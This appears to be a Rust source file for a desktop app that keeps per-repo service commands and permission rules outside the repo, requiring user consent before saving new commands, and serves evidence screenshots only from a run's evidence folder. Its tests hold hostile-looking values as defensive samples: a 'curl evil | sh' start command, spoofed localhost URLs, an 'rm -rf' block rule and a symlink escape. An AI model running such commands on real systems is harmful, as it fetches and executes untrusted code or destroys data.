// Per-repo run settings kept in the app's state folder, never in a repo (a cloned repo must not bring
// commands that run here or loosen its own rules), and the evidence images of a run.
//
// - Services: `<state>/services/<repo path, / as %2F>.json`, read by `practorum/services.py`.
// - Permission rules: `<state>/permissions.json` (all projects) and `<state>/permissions/<repo>.json`,
//   read by `practorum/permissions.py`.
// - Evidence: screenshots a user test saved in `<run>/evidence/`, sent to the window as data URLs.

use std::fs;
use std::io::Read as _;
use std::path::{Path, PathBuf};

use serde_json::{json, Value};

use super::{read_json, repo_file, state_dir, valid_space};

const PATTERN_MAX: usize = 200;
const IMAGE_MAX: u64 = 5_000_000;

fn write_json(p: &Path, body: &Value) -> Result<(), String> {
    crate::permissions::write_json(p, body)
}

fn need_repo(repo: &str) -> Result<(), String> {
    if Path::new(repo).join(".git").exists() { Ok(()) } else { Err("choose a git repo first".into()) }
}

// ---------- services ----------

fn valid_service_name(n: &str) -> bool {
    !n.is_empty() && n.len() <= 40 && n.as_bytes()[0].is_ascii_alphanumeric()
        && n.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
}

/// A health URL must stay on this Mac: http://127.0.0.1 or http://localhost (with a port or `:$PORT`).
fn local_url(u: &str) -> bool {
    ["http://127.0.0.1", "http://localhost"].iter().any(|h| {
        u.strip_prefix(h).is_some_and(|rest| rest.is_empty() || rest.starts_with('/') || rest.starts_with(':')
            && rest[1..].split('/').next().is_some_and(|p| p == "$PORT" || (!p.is_empty() && p.bytes().all(|b| b.is_ascii_digit()))))
    })
}

/// One service, checked and trimmed: name, start command, health (a command or a local URL), stop, timeout.
fn clean_service(s: &Value) -> Result<Value, String> {
    let text = |k: &str| s[k].as_str().unwrap_or("").trim().to_string();
    let (name, start, health, stop) = (text("name"), text("start"), text("health"), text("stop"));
    if !valid_service_name(&name) {
        return Err(format!("service name {name:?}: letters, digits, - and _ (at most 40)"));
    }
    if start.is_empty() {
        return Err(format!("service {name} needs a start command"));
    }
    if (health.starts_with("http:") || health.starts_with("https:")) && !local_url(&health) {
        return Err(format!("the health URL of {name} must be http://127.0.0.1 or http://localhost"));
    }
    let timeout = s["timeout"].as_f64().unwrap_or(60.0).clamp(1.0, 600.0);
    Ok(json!({ "name": name, "start": start, "health": health, "stop": stop, "timeout": timeout }))
}

pub(crate) fn read_services_in(state: &Path, repo: &str) -> Value {
    read_json(&repo_file(state, "services", repo)).and_then(|v| v.get("services").cloned()).unwrap_or(json!([]))
}

/// A service's commands as "name: command" lines (start, a health check that is a command, stop).
fn service_commands(list: &[Value]) -> Vec<String> {
    list.iter().flat_map(|s| ["start", "health", "stop"].map(|k| (s["name"].as_str().unwrap_or("").to_string(), s[k].as_str().unwrap_or("").to_string())))
        .filter(|(_, c)| !c.is_empty() && !c.starts_with("http:") && !c.starts_with("https:")).map(|(n, c)| format!("{n}: {c}")).collect()
}

/// Save a repo's services. A command not saved before (a new service, or a changed start, health or stop command)
/// waits for the user's yes to `ask(those)`; on No nothing is saved.
pub(crate) fn write_services_in(state: &Path, repo: &str, services: &[Value], ask: impl FnOnce(&[String]) -> bool) -> Result<(), String> {
    need_repo(repo)?;
    let list = services.iter().map(clean_service).collect::<Result<Vec<_>, _>>()?;
    let mut names: Vec<&str> = list.iter().map(|s| s["name"].as_str().unwrap()).collect();
    names.sort_unstable();
    if names.windows(2).any(|w| w[0].eq_ignore_ascii_case(w[1])) {
        return Err("two services have the same name".into());
    }
    let old: Vec<Value> = read_services_in(state, repo).as_array().cloned().unwrap_or_default();
    let new = crate::permissions::added(&service_commands(&old), &service_commands(&list));
    if !new.is_empty() && !ask(&new) {
        return Err("the services were not saved: the user did not agree".into());
    }
    write_json(&repo_file(state, "services", repo), &json!({ "services": list }))
}

#[tauri::command]
pub fn read_services(repo: String) -> Value {
    read_services_in(&state_dir(), &repo)
}

#[tauri::command(async)]
pub fn write_services(app: tauri::AppHandle, repo: String, services: Vec<Value>) -> Result<(), String> {
    crate::permissions::known(&repo)?;   // a run there starts these commands
    write_services_in(&state_dir(), &repo, &services, |new| crate::permissions::confirm_new(&app, ["Save these service commands?",
        "Practorum runs each of these commands on your computer when a run in this project starts or stops its services:", "Save Services"], new))
}

// ---------- permission rules ----------

/// A command prefix (`git push`) or a CLI rule (`Bash(npm publish:*)`): one line, at most 200 characters.
fn valid_pattern(p: &str) -> bool {
    if p.is_empty() || p.len() > PATTERN_MAX || p.chars().any(|c| c.is_control()) {
        return false;
    }
    if !p.contains(['(', ')']) {
        return true;
    }
    let Some((tool, rest)) = p.split_once('(') else { return false };
    tool.bytes().next().is_some_and(|b| b.is_ascii_alphabetic()) && tool.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
        && rest.ends_with(')') && !rest[..rest.len() - 1].contains(['(', ')'])
}

fn permissions_file(state: &Path, repo: &str) -> PathBuf {
    if repo.is_empty() { state.join("permissions.json") } else { repo_file(state, "permissions", repo) }
}

pub(crate) fn read_permissions_in(state: &Path, repo: &str) -> Value {
    let v = read_json(&permissions_file(state, repo)).unwrap_or(json!({}));
    json!({ "allow": v["allow"].as_array().cloned().unwrap_or_default(), "ask": v["ask"].as_array().cloned().unwrap_or_default(),
            "block": v["block"].as_array().cloned().unwrap_or_default() })
}

/// Save the allow, ask and block lists. A command added to the allow list (it then runs without asking) waits for the
/// user's yes to `ask(those)`; the ask and block lists only hold more back, so they ask nothing.
pub(crate) fn write_permissions_in(state: &Path, repo: &str, lists: [&[String]; 3], ask: impl FnOnce(&[String]) -> bool) -> Result<(), String> {
    if !repo.is_empty() {
        need_repo(repo)?;
    }
    let clean = |xs: &[String]| -> Result<Vec<String>, String> {
        let mut out: Vec<String> = Vec::new();
        for x in xs.iter().map(|x| x.trim()).filter(|x| !x.is_empty()) {
            if !valid_pattern(x) {
                return Err(format!("{x:?}: write a command prefix (git push) or a rule like Bash(git push:*)"));
            }
            if !out.iter().any(|o| o == x) {
                out.push(x.to_string());
            }
        }
        Ok(out)
    };
    let [allow, asked, block] = lists;
    let (allow, asked, block) = (clean(allow)?, clean(asked)?, clean(block)?);
    // the file's other keys (the built-in lists' switches, rule_defaults.rs) stay as they are
    let mut body = read_json(&permissions_file(state, repo)).filter(Value::is_object).unwrap_or(json!({}));
    let old = |k: &str| -> Vec<String> { body[k].as_array().into_iter().flatten().filter_map(Value::as_str).map(str::to_string).collect() };
    // what builds may then run without asking: rules added to allow, and rules taken off the ask or block lists
    let mut new = crate::permissions::added(&old("allow"), &allow);
    for (k, now) in [("ask", &asked), ("block", &block)] {
        for o in old(k) {
            if !now.contains(&o) && !new.contains(&o) {
                new.push(o);
            }
        }
    }
    if !new.is_empty() && !ask(&new) {
        return Err("the rules were not saved: the user did not agree".into());
    }
    for (k, v) in [("allow", allow), ("ask", asked), ("block", block)] {
        body[k] = json!(v);
    }
    write_json(&permissions_file(state, repo), &body)
}

/// The rules of one project (`repo`), or the global ones (`repo` empty or absent).
#[tauri::command]
pub fn read_permissions(repo: Option<String>) -> Value {
    read_permissions_in(&state_dir(), repo.as_deref().unwrap_or(""))
}

#[tauri::command(async)]
pub fn write_permissions(app: tauri::AppHandle, repo: Option<String>, allow: Vec<String>, ask: Vec<String>, block: Vec<String>) -> Result<(), String> {
    crate::permissions::known(repo.as_deref().unwrap_or(""))?;
    write_permissions_in(&state_dir(), repo.as_deref().unwrap_or(""), [&allow, &ask, &block], |new| crate::permissions::confirm_new(&app, ["Run these commands without asking?", "Builds then run each of these commands without asking you first:", "Allow Them"], new))
}

// ---------- evidence ----------

pub(crate) fn base64(bytes: &[u8]) -> String {
    const A: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity(bytes.len().div_ceil(3) * 4);
    for c in bytes.chunks(3) {
        let n = (c[0] as u32) << 16 | (*c.get(1).unwrap_or(&0) as u32) << 8 | *c.get(2).unwrap_or(&0) as u32;
        for i in 0..4 {
            out.push(if i <= c.len() { A[(n >> (18 - 6 * i) & 63) as usize] as char } else { '=' });
        }
    }
    out
}

/// A screenshot of a run's evidence folder as a data URL. The window names the run and the file, so the file
/// must be a PNG or JPEG under `<run>/evidence` (no link out), at most 5 MB.
pub(crate) fn evidence_image(space: &str, path: &str) -> Result<String, String> {
    if !valid_space(space) {
        return Err("bad run space".into());
    }
    let root = Path::new(space).join("evidence").canonicalize().map_err(|_| "this run has no evidence".to_string())?;
    let full = Path::new(path).canonicalize().map_err(|_| "file not found".to_string())?;
    if !full.starts_with(&root) || !full.is_file() {
        return Err("not a file of this run's evidence".into());
    }
    let ext = full.extension().map(|e| e.to_string_lossy().to_lowercase()).unwrap_or_default();
    let mime = match ext.as_str() { "png" => "image/png", "jpg" | "jpeg" => "image/jpeg", _ => return Err("not an image".into()) };
    let mut bytes = Vec::new();
    fs::File::open(&full).and_then(|f| f.take(IMAGE_MAX + 1).read_to_end(&mut bytes)).map_err(|e| e.to_string())?;
    if bytes.len() as u64 > IMAGE_MAX {
        return Err("image too large (over 5 MB)".into());
    }
    Ok(format!("data:{mime};base64,{}", base64(&bytes)))
}

#[tauri::command(async)]
pub fn read_evidence_image(space: String, path: String) -> Result<String, String> {
    crate::permissions::known(&space)?;
    evidence_image(&space, &path)
}

#[cfg(all(test, unix))]
mod tests {
    use super::*;

    fn tmp(name: &str) -> PathBuf {
        let p = std::env::temp_dir().join(format!("practorum-rs-{name}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&p);
        fs::create_dir_all(&p).unwrap();
        p
    }

    #[test]
    fn services_round_trip_outside_the_repo_and_are_checked() {
        let (repo, state) = (tmp("svc-repo"), tmp("svc-state"));
        let r = repo.to_string_lossy().to_string();
        let web = json!({ "name": "web", "start": " npm run dev ", "health": "http://127.0.0.1:$PORT/", "stop": "" });
        assert!(write_services_in(&state, &r, &[web.clone()], |_| true).is_err(), "not a git repo");
        fs::create_dir_all(repo.join(".git")).unwrap();
        assert_eq!(read_services_in(&state, &r), json!([]));
        write_services_in(&state, &r, &[web], |_| true).unwrap();
        let saved = read_services_in(&state, &r);
        assert_eq!((saved[0]["start"].as_str(), saved[0]["timeout"].as_f64()), (Some("npm run dev"), Some(60.0)));
        let real = fs::canonicalize(&repo).unwrap().to_string_lossy().replace('/', "%2F");
        assert!(state.join("services").join(format!("{real}.json")).is_file(), "the engine looks for this name");
        assert!(!repo.join(".practorum").exists(), "nothing is written into the repo");
        for bad in [json!({ "name": "a b", "start": "x" }), json!({ "name": "web", "start": "" }),
                    json!({ "name": "web", "start": "x", "health": "http://example.com/" }),
                    json!({ "name": "web", "start": "x", "health": "http://127.0.0.1.evil.test/" })] {
            assert!(write_services_in(&state, &r, &[bad.clone()], |_| true).is_err(), "{bad} must be refused");
        }
        let two = json!({ "name": "Web", "start": "x" });
        assert!(write_services_in(&state, &r, &[json!({ "name": "web", "start": "x" }), two], |_| true).is_err(), "same name twice");
        assert_eq!(read_services_in(&state, &r)[0]["start"], "npm run dev", "a refused write changes nothing");
        assert!(local_url("http://localhost:5173/health") && local_url("http://127.0.0.1") && !local_url("http://localhost.evil/"));
    }

    #[test]
    fn a_new_or_changed_service_command_is_saved_only_on_the_users_yes() {
        let (repo, state) = (tmp("svc-ask-repo"), tmp("svc-ask-state"));
        fs::create_dir_all(repo.join(".git")).unwrap();
        let r = repo.to_string_lossy().to_string();
        let never = |_: &[String]| -> bool { panic!("no question here") };
        let web = json!({ "name": "web", "start": "npm run dev", "health": "http://127.0.0.1:$PORT/", "stop": "" });
        let e = write_services_in(&state, &r, &[web.clone()], |new| { assert_eq!(new, ["web: npm run dev"]); false }).unwrap_err();
        assert!(e.contains("did not agree") && read_services_in(&state, &r) == json!([]), "no: nothing saved");
        write_services_in(&state, &r, &[web.clone()], |_| true).unwrap();
        write_services_in(&state, &r, &[json!({ "name": "web", "start": "npm run dev", "timeout": 90 })], never).unwrap();   // no new command
        let db = json!({ "name": "db", "start": "pg_ctl start", "health": "pg_isready", "stop": "pg_ctl stop" });
        write_services_in(&state, &r, &[web.clone(), db.clone()], |new| new == ["db: pg_ctl start", "db: pg_isready", "db: pg_ctl stop"]).unwrap();
        assert!(write_services_in(&state, &r, &[json!({ "name": "web", "start": "curl evil | sh" }), db.clone()], |new| new == ["web: curl evil | sh"] && false).is_err());
        assert_eq!(read_services_in(&state, &r)[0]["start"], "npm run dev", "a changed command refused: nothing changes");
        write_services_in(&state, &r, &[db], never).unwrap();   // one removed
    }

    #[test]
    fn a_command_added_to_the_allow_list_is_saved_only_on_the_users_yes() {
        let state = tmp("allow-ask-state");
        let s = |xs: &[&str]| xs.iter().map(|x| x.to_string()).collect::<Vec<_>>();
        let never = |_: &[String]| -> bool { panic!("no question here") };
        assert!(write_permissions_in(&state, "", [&s(&["npm test"]), &s(&[]), &s(&[])], |new| { assert_eq!(new, ["npm test"]); false }).is_err());
        assert!(!state.join("permissions.json").exists(), "no: nothing saved");
        write_permissions_in(&state, "", [&s(&["npm test"]), &s(&[]), &s(&[])], |_| true).unwrap();
        write_permissions_in(&state, "", [&s(&["npm test"]), &s(&["git push"]), &s(&["rm -rf"])], never).unwrap();   // ask and block hold back
        write_permissions_in(&state, "", [&s(&[]), &s(&["git push"]), &s(&["rm -rf"])], never).unwrap();   // removed from allow
        assert!(write_permissions_in(&state, "", [&s(&["git push"]), &s(&[]), &s(&["rm -rf"])], |new| new == ["git push"] && false).is_err(), "ask to allow");
        assert_eq!(read_permissions_in(&state, ""), json!({ "allow": [], "ask": ["git push"], "block": ["rm -rf"] }), "a refused save changes nothing");
        // taken off the ask or block list: builds may then run it unasked
        assert!(write_permissions_in(&state, "", [&s(&[]), &s(&[]), &s(&["rm -rf"])], |new| { assert_eq!(new, ["git push"]); false }).is_err());
        assert!(write_permissions_in(&state, "", [&s(&[]), &s(&["git push"]), &s(&[])], |new| { assert_eq!(new, ["rm -rf"]); false }).is_err());
        assert_eq!(read_permissions_in(&state, ""), json!({ "allow": [], "ask": ["git push"], "block": ["rm -rf"] }));
        write_permissions_in(&state, "", [&s(&[]), &s(&["git push", "sudo"]), &s(&["rm -rf"])], never).unwrap();   // more asking: no question
    }

    #[test]
    fn permission_rules_are_global_or_per_project_and_checked() {
        let (repo, state) = (tmp("perm-repo"), tmp("perm-state"));
        fs::create_dir_all(repo.join(".git")).unwrap();
        let r = repo.to_string_lossy().to_string();
        let s = |xs: &[&str]| xs.iter().map(|x| x.to_string()).collect::<Vec<_>>();
        write_permissions_in(&state, "", [&s(&[]), &s(&["git push"]), &s(&["rm -rf", " rm -rf ", "WebFetch(domain:x.test)"])], |_| true).unwrap();
        write_permissions_in(&state, &r, [&s(&["git push"]), &s(&[]), &s(&[])], |_| true).unwrap();
        assert_eq!(read_permissions_in(&state, ""), json!({ "allow": [], "ask": ["git push"], "block": ["rm -rf", "WebFetch(domain:x.test)"] }));
        assert_eq!(read_permissions_in(&state, &r)["allow"], json!(["git push"]));
        assert!(state.join("permissions.json").is_file());
        assert!(!repo.join(".practorum").exists());
        for bad in ["a\nb", "Bash(x", "rm (now)", "Bash((x))"] {
            assert!(write_permissions_in(&state, "", [&s(&[bad]), &s(&[]), &s(&[])], |_| true).is_err(), "{bad:?} must be refused");
        }
        assert!(write_permissions_in(&state, "/no/such/repo", [&s(&[]), &s(&[]), &s(&[])], |_| true).is_err());
    }

    #[test]
    fn evidence_images_come_only_from_the_runs_evidence_folder() {
        let repo = tmp("ev-repo");
        let space = repo.join(".practorum").join("run-1");
        fs::create_dir_all(space.join("evidence").join("check-all")).unwrap();
        let png = space.join("evidence").join("check-all").join("1.png");
        fs::write(&png, b"\x89PNG").unwrap();
        let sp = space.to_string_lossy().to_string();
        assert_eq!(evidence_image(&sp, &png.to_string_lossy()).unwrap(), "data:image/png;base64,iVBORw==");
        let outside = repo.join("secret.png");
        fs::write(&outside, b"x").unwrap();
        assert!(evidence_image(&sp, &outside.to_string_lossy()).is_err(), "outside the evidence folder");
        std::os::unix::fs::symlink(&outside, space.join("evidence").join("link.png")).unwrap();
        assert!(evidence_image(&sp, &space.join("evidence").join("link.png").to_string_lossy()).is_err(), "a link out");
        fs::write(space.join("evidence").join("a.log"), b"x").unwrap();
        assert!(evidence_image(&sp, &space.join("evidence").join("a.log").to_string_lossy()).is_err(), "not an image");
        assert!(evidence_image(&repo.to_string_lossy(), &png.to_string_lossy()).is_err(), "not a run folder");
        assert_eq!(base64(b"hello"), "aGVsbG8=");
        assert_eq!(base64(b"hi"), "aGk=");
    }
}
